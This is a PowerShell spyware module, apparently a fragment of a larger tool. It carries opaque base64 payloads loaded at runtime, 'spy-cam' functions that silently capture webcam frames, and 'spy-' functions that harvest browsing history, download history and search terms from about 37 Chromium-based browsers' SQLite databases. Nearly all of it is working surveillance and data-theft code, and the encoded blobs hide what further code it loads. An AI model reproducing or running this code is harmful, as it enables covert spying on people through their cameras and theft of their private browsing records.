uEwYVdyPNlrAymCeGe+BHCqEwuGII7YMe4XnSwoPQiNYqQn3QVSqfVt0VgToyIgL/rS6K8LXwtUk4l8iJ7ggriggUBeE2xm3wU4mJjZxptOHnsPh/twX/slmfHjoLZ/m46925A4Qft0zhf/DUo/j4GXMX384k8PuFNV0LlzS1tCxqbGhp7OhqaGoabGzoaGrramhs7Gjsam9qamtfsBDzaeafTLNB2pwgi48aJOuz9RiRk8+FHc1LGhciG81tS1qdOAeO4nPBwo62hYANjR2LyWfXkobOxpYO+Gxu7Ohu7OxYtAj/sUE+21uWLOhoXYI4Fy9opNSbGzo6u8knxYm8tbTh12bJZ3N7W2tjW3Nzw4LONpV65+KWTif1riVt+am3HDv1tvaulqZGlL2tdWGn9Nm+aDECNnZ0NDbiGeL2BfgviZw4m48dp/TZsRA+B/8Vn+3dx46zZWHnopa2tuaGruauNvLZ3dDW2YokGtsaF3Qv7FrSjYe8c1Nv/1fz2dn0/j7RqeQLvxkBVgaMIuBAY0NjlAs4EGvob2yJcsDopsb+aE4S5LMdmTmWz0Z6NTVSX2pExES6Mpx8teY37jGyzT4XNC9qRjM2tDZ3qcZta2pBn+TGbe3sbFuA/z7KyeeiY+dzYefCBc3d3d3w1L2kobWbOkxzx+KGxuaFCzsXLF7UtagN/+PLJVqwqL1pQWtHQ3PngpaG1vb2VuQTfXbJokUtTa1tS7q72/DvSuSzs6l9YWdzW2dDZ0cnUm9s6mjoXNjOAxD5bGlFT8df0OQ0Wev7l13+usciTTSvSITxUA3u5QmnMje1zQ/jrpTw5Ec9wti8T2Mrn/4wp17+zQW/uonnX3Q+8tWW4w8bV12J5OJh3A+P+xLZXI7F+NZSeh2ezT/W8f9e////wh+l0FprHQbb/3v9f+/1vwE="

$devices={[AForge.Video.DirectShow.FilterInfoCollection]::new([Guid]::new("860bb310-5d01-11d0-bd3b-00a0c911ce86"))}
function spy-cam($num) {
	[cam]::captured = $false
	$videoSource = [AForge.Video.DirectShow.VideoCaptureDevice]::new((&$devices)[$num].MonikerString)
	$handler = [Delegate]::CreateDelegate([AForge.Video.NewFrameEventHandler],[cam].GetMethod("VideoSource_NewFrame"))
	$videoSource.add_NewFrame($handler)

	try {
		$videoSource.Start()
		$null = [cam]::WaitHandle.WaitOne()
	}
	finally {
		$videoSource.remove_NewFrame($handler)

		if ($videoSource.IsRunning) {
			$videoSource.SignalToStop()
			$videoSource.WaitForStop()
		}
	}

}
function spy-getcam {
	if ((&$devices).count -eq 0) {
		"No Cameras Found!"
	}
	else {
		$i = 0
		(&$devices) | % {
			[pscustomobject]@{
				DeviceName = $_.Name
				DeviceNumber = $i
			} 
			$i++
		}
	}
}
# from https://github.com/arsium/ChromeHistory
$ChromiumPaths = [Collections.Generic.Dictionary[[string],[string]]]::new()
$ChromiumPaths.Add("Chrome", "$env:LocalAppData\Google\Chrome\User Data")
$ChromiumPaths.Add("AVG Browser", "$env:LocalAppData\AVG\Browser\User Data")
$ChromiumPaths.Add("Kinza", "$env:LocalAppData\Kinza\User Data")
$ChromiumPaths.Add("URBrowser", "$env:LocalAppData\URBrowser\User Data")
$ChromiumPaths.Add("AVAST Software", "$env:LocalAppData\AVAST Software\Browser\User Data")
$ChromiumPaths.Add("SalamWeb", "$env:LocalAppData\SalamWeb\User Data")
$ChromiumPaths.Add("CCleaner", "$env:LocalAppData\CCleaner Browser\User Data")
$ChromiumPaths.Add("Opera", "$env:AppData\Opera Software\Opera Stable")
$ChromiumPaths.Add("Yandex", "$env:LocalAppData\Yandex\YandexBrowser\User Data")
$ChromiumPaths.Add("Slimjet", "$env:LocalAppData\Slimjet\User Data")
$ChromiumPaths.Add("360 Browser", "$env:LocalAppData\360Chrome\Chrome\User Data")
$ChromiumPaths.Add("Comodo Dragon", "$env:LocalAppData\Comodo\Dragon\User Data")
$ChromiumPaths.Add("CoolNovo", "$env:LocalAppData\MapleStudio\ChromePlus\User Data")
$ChromiumPaths.Add("Chromium | SRWare Iron Browser", "$env:LocalAppData\Chromium\User Data")
$ChromiumPaths.Add("Torch Browser", "$env:LocalAppData\Torch\User Data")
$ChromiumPaths.Add("Brave Browser", "$env:LocalAppData\BraveSoftware\Brave-Browser\User Data")
$ChromiumPaths.Add("Iridium Browser", "$env:LocalAppData\Iridium\User Data")
$ChromiumPaths.Add("Opera Neon", "$env:LocalAppData\Opera Software\Opera Neon\User Data")
$ChromiumPaths.Add("7Star", "$env:LocalAppData\7Star\7Star\User Data")
$ChromiumPaths.Add("Amigo", "$env:LocalAppData\Amigo\User Data")
$ChromiumPaths.Add("Blisk", "$env:LocalAppData\Blisk\User Data")
$ChromiumPaths.Add("CentBrowser", "$env:LocalAppData\CentBrowser\User Data")
$ChromiumPaths.Add("Chedot", "$env:LocalAppData\Chedot\User Data")
$ChromiumPaths.Add("CocCoc", "$env:LocalAppData\CocCoc\Browser\User Data")
$ChromiumPaths.Add("Elements Browser", "$env:LocalAppData\Elements Browser\User Data")
$ChromiumPaths.Add("Epic Privacy Browser", "$env:LocalAppData\Epic Privacy Browser\User Data")
$ChromiumPaths.Add("Kometa", "$env:LocalAppData\Kometa\User Data")
$ChromiumPaths.Add("Orbitum", "$env:LocalAppData\Orbitum\User Data")
$ChromiumPaths.Add("Sputnik", "$env:LocalAppData\Sputnik\Sputnik\User Data")
$ChromiumPaths.Add("uCozMedia", "$env:LocalAppData\uCozMedia\Uran\User Data")
$ChromiumPaths.Add("Vivaldi", "$env:LocalAppData\Vivaldi\User Data")
$ChromiumPaths.Add("Sleipnir 6", "$env:AppData\Fenrir Inc\Sleipnir5\setting\modules\ChromiumViewer")
$ChromiumPaths.Add("Citrio", "$env:LocalAppData\CatalinaGroup\Citrio\User Data")
$ChromiumPaths.Add("Coowon", "$env:LocalAppData\Coowon\Coowon\User Data")
$ChromiumPaths.Add("Liebao Browser", "$env:LocalAppData\liebao\User Data")
$ChromiumPaths.Add("QIP Surf", "$env:LocalAppData\QIP Surf\User Data")
$ChromiumPaths.Add("Edge Chromium", "$env:LocalAppData\Microsoft\Edge\User Data")
load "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"
function GetDateFromWebkitTime($s) {
	return [DateTime]::new(1601, 1, 1).Add([TimeSpan]::FromSeconds([double]$s * 1E-06))
}
function GetAllProfiles($DirectoryPath) {
	$list = @()
	$list += $DirectoryPath + "\Default\History"
	$list += $DirectoryPath + "\History"
	if (Test-Path $DirectoryPath) {
		foreach ($text in [IO.Directory]::GetDirectories($DirectoryPath)) {
			if ($text.Contains("Profile")) {
				$list += $text + "\History"
			}
		}
	}
	return $list
}

function History_Recovery($path, $browser) {
	$list = [Collections.Generic.List[object]]::new()
	foreach ($text in (GetAllProfiles($path))) {
		if (-not (Test-Path $text)) {
			continue
		}
		$sqliteHandler = [SqliteHandler]::new($text)
		if ($sqliteHandler.ReadTable("urls")) {
			for ($j = 0; $j -le $sqliteHandler.GetRowCount() - 1; $j++) {
				$data = [PSCustomObject]@{
					browser = $browser
					Title = $sqliteHandler.GetValue($j, "title")
					URL = $sqliteHandler.GetValue($j, "url")
					visit_count = $sqliteHandler.GetValue($j, "visit_count")
					last_visit_Time = GetDateFromWebkitTime($sqliteHandler.GetValue($j, "last_visit_Time"))
				}
				$list.Add($data)
			}
		}
		return $list
	}
}
function Downloads_Recovery($path, $browser) {
	$list = [Collections.Generic.List[object]]::new()
	foreach ($text in (GetAllProfiles($path))) {
		if (-not (Test-Path $text)) {
			continue
		}
		$sqliteHandler = [SqliteHandler]::new($text)
		if ($sqliteHandler.ReadTable("downloads")) {
			for ($j = 0; $j -le $sqliteHandler.GetRowCount() - 1; $j++) {
				$data = [PSCustomObject]@{
					browser = $browser
					tab_url = $sqliteHandler.GetValue($j, "tab_url")
					target_path = $sqliteHandler.GetValue($j, "target_path")
					total_bytes = $sqliteHandler.GetValue($j, "total_bytes")
					start_time = GetDateFromWebkitTime($sqliteHandler.GetValue($j, "start_time"))
				}
				$list.Add($data)
			}
		}
		return ($list | Format-List)
	}
}
function keywordSearchTermsHistory($path, $browser) {
	$list = [Collections.Generic.List[string]]::new()
	foreach ($text in (GetAllProfiles($path))) {
		if (-not (Test-Path $text)) {
			continue
		}
		$sqliteHandler = [SqliteHandler]::new($text)
		if ($sqliteHandler.ReadTable("keyword_search_terms")) {
			for ($j = 0; $j -le $sqliteHandler.GetRowCount() - 1; $j++) {
				$term = $sqliteHandler.GetValue($j, "term")
				$list.Add($term)
			}
		}
		return $list
	}
}
function spy-browsinghistory {
	$list = [Collections.Generic.List[object]]::new()
	foreach ($keyValuePair in $ChromiumPaths.GetEnumerator()) {
		try {
			$list.AddRange((History_Recovery $keyValuePair.Value $keyValuePair.Key))
		}
		catch {}
	}
	return ($list | Format-List)
}
function spy-downloadhistory {
	$list = [Collections.Generic.List[object]]::new()
	foreach ($keyValuePair in $ChromiumPaths.GetEnumerator()) { 
		try {
			$list.AddRange((Downloads_Recovery $keyValuePair.Value $keyValuePair.Key))
		}
		catch {}
	}
	return ($list | Format-List)
}
function spy-searchhistory {
	$list = [Collections.Generic.List[string]]::new()
	foreach ($keyValuePair in $ChromiumPaths.GetEnumerator()) {
		try {
			$list.AddRange((keywordSearchTermsHistory $keyValuePair.Value $keyValuePair.Key))
		}
		catch {}
	}
	return $list
}